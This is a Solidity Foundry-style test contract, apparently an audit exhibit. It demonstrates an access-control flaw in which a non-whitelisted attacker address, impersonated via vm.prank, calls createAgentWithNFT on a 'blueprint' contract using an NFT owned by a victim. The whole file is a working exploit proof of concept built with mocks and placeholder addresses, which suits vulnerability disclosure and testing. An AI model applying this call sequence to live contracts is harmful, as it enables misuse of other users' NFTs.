// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        MockERC721 nft = new MockERC721();
        nft.mint(victim, 1);
        blueprint.setNFTContractAddress(address(nft));

        bytes32 pid = keccak256("victim-nft-project");
        string memory proposal = "base64Proposal";
        string memory serverURL = "https://app.crestal.network";

        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            pid,
            proposal,
            address(0),
            serverURL,
            uint256(1)
        );

        vm.prank(attacker);
        (bool ok, ) = address(blueprint).call(data);
        assertTrue(ok, "non-whitelisted attacker created agent with victim NFT");
    }
}
